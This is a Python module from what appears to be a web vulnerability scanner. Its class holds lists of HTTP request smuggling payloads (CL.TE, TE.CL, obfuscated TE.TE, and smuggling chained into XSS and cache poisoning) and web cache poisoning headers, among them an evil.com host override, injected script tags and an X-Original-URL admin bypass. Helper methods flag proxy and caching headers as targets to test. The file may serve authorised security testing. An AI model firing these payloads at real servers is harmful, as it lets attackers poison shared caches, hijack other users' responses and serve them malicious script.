import re
from typing import Dict, List, Any


class SmugglingCacheExploits:
    """HTTP Request Smuggling and Web Cache Poisoning exploits."""

    def generate_smuggling_payloads(self, url: str) -> List[Dict]:
        return [
            {
                'name': 'CL.TE Smuggling',
                'description': 'Front-end uses Content-Length, back-end uses Transfer-Encoding',
                'payload': 'POST / HTTP/1.1\r\nHost: target.com\r\nContent-Length: 13\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nSMUGGLED',
                'detection': 'SMUGGLED appears in next request',
                'severity': 'CRITICAL',
                'type': 'smuggling',
            },
            {
                'name': 'TE.CL Smuggling',
                'description': 'Front-end uses Transfer-Encoding, back-end uses Content-Length',
                'payload': 'POST / HTTP/1.1\r\nHost: target.com\r\nTransfer-Encoding: chunked\r\nContent-Length: 3\r\n\r\n8\r\nSMUGGLED\r\n0\r\n\r\n',
                'detection': 'SMUGGLED processed as separate request',
                'severity': 'CRITICAL',
                'type': 'smuggling',
            },
            {
                'name': 'TE.TE Obfuscated',
                'description': 'Both support TE but obfuscated differently',
                'payload': 'POST / HTTP/1.1\r\nHost: target.com\r\nTransfer-encoding: chunked\r\nTransfer-Encoding: identity\r\n\r\n5\r\nhello\r\n0\r\n\r\n',
                'detection': 'Confusion between chunked and identity',
                'severity': 'CRITICAL',
                'type': 'smuggling',
            },
            {
                'name': 'H2.CL Smuggling (HTTP/2)',
                'description': 'HTTP/2 to HTTP/1.1 downgrade smuggling',
                'payload': 'Send HTTP/2 request with content-length header that differs from actual body',
                'detection': 'Request splitting via HTTP/2',
                'severity': 'CRITICAL',
                'type': 'smuggling',
            },
            {
                'name': 'Smuggling to XSS',
                'description': 'Use smuggling to inject XSS into another user\'s response',
                'payload': 'Smuggle: GET /search?q=<script>alert(1)</script> HTTP/1.1',
                'detection': 'Victim receives XSS payload',
                'severity': 'CRITICAL',
                'type': 'smuggling',
            },
            {
                'name': 'Smuggling to Cache Poisoning',
                'description': 'Poison cache with smuggled request',
                'payload': 'Smuggle malicious request that gets cached',
                'detection': 'All users receive poisoned response',
                'severity': 'CRITICAL',
                'type': 'smuggling',
            },
        ]

    def generate_cache_poison_payloads(self) -> List[Dict]:
        return [
            {
                'name': 'X-Forwarded-Host Poisoning',
                'header': 'X-Forwarded-Host: evil.com',
                'detection': 'evil.com appears in cached response (scripts, links)',
                'severity': 'HIGH',
                'type': 'cache_poison',
            },
            {
                'name': 'X-Forwarded-For Poisoning',
                'header': 'X-Forwarded-For: <script>alert(1)</script>',
                'detection': 'script tag in cached response',
                'severity': 'HIGH',
                'type': 'cache_poison',
            },
            {
                'name': 'X-Original-URL Poisoning',
                'header': 'X-Original-URL: /admin',
                'detection': 'admin content served from cache',
                'severity': 'HIGH',
                'type': 'cache_poison',
            },
            {
                'name': 'Referer Poisoning',
                'header': 'Referer: https://evil.com/<script>alert(1)</script>',
                'detection': 'referer value reflected in cached page',
                'severity': 'MEDIUM',
                'type': 'cache_poison',
            },
            {
                'name': 'Fat GET Request',
                'description': 'Add body to GET request — some caches key on URL only',
                'payload': 'GET /page HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nx=<script>alert(1)</script>',
                'detection': 'body parameter reflected in cached response',
                'severity': 'HIGH',
                'type': 'cache_poison',
            },
            {
                'name': 'Parameter Cloaking',
                'description': 'Use semicolons to hide parameters from cache key',
                'payload': 'GET /page;param=evil HTTP/1.1',
                'detection': 'parameter processed but not in cache key',
                'severity': 'HIGH',
                'type': 'cache_poison',
            },
        ]

    def detect_smuggling_indicators(self, headers: Dict) -> List[Dict]:
        """Detect if target might be vulnerable to request smuggling."""
        findings = []
        h = {k.lower(): v for k, v in headers.items()}
        
        has_cl = 'content-length' in h
        has_te = 'transfer-encoding' in h
        
        if has_cl and has_te:
            findings.append({
                'type': 'smuggling_indicator',
                'severity': 'CRITICAL',
                'detail': 'Both Content-Length and Transfer-Encoding present — potential smuggling',
                'confidence': 0.8,
            })
        
        if 'alt-svc' in h and 'h2' in h.get('alt-svc', ''):
            findings.append({
                'type': 'h2_detected',
                'severity': 'MEDIUM',
                'detail': 'HTTP/2 detected — test for H2.CL smuggling',
                'confidence': 0.5,
            })
        
        proxy_headers = ['via', 'x-forwarded-for', 'x-forwarded-host', 'x-real-ip']
        proxy_count = sum(1 for h_name in proxy_headers if h_name in h)
        if proxy_count > 0:
            findings.append({
                'type': 'proxy_detected',
                'severity': 'MEDIUM',
                'detail': f'Reverse proxy detected ({proxy_count} proxy headers) — test for smuggling',
                'confidence': 0.6,
            })
        
        return findings

    def detect_cache_indicators(self, headers: Dict) -> List[Dict]:
        """Detect if target uses caching."""
        findings = []
        h = {k.lower(): v for k, v in headers.items()}
        
        cache_headers = ['x-cache', 'cf-cache-status', 'x-cache-hits', 'age', 'x-varnish']
        for ch in cache_headers:
            if ch in h:
                findings.append({
                    'type': 'cache_detected',
                    'severity': 'MEDIUM',
                    'detail': f'Caching detected: {ch}: {h[ch]}',
                    'confidence': 0.7,
                })
                break
        
        if 'cache-control' in h:
            cc = h['cache-control']
            if 'public' in cc:
                findings.append({
                    'type': 'public_cache',
                    'severity': 'MEDIUM',
                    'detail': f'Public cache allowed: {cc}',
                    'confidence': 0.6,
                })
        
        return findings
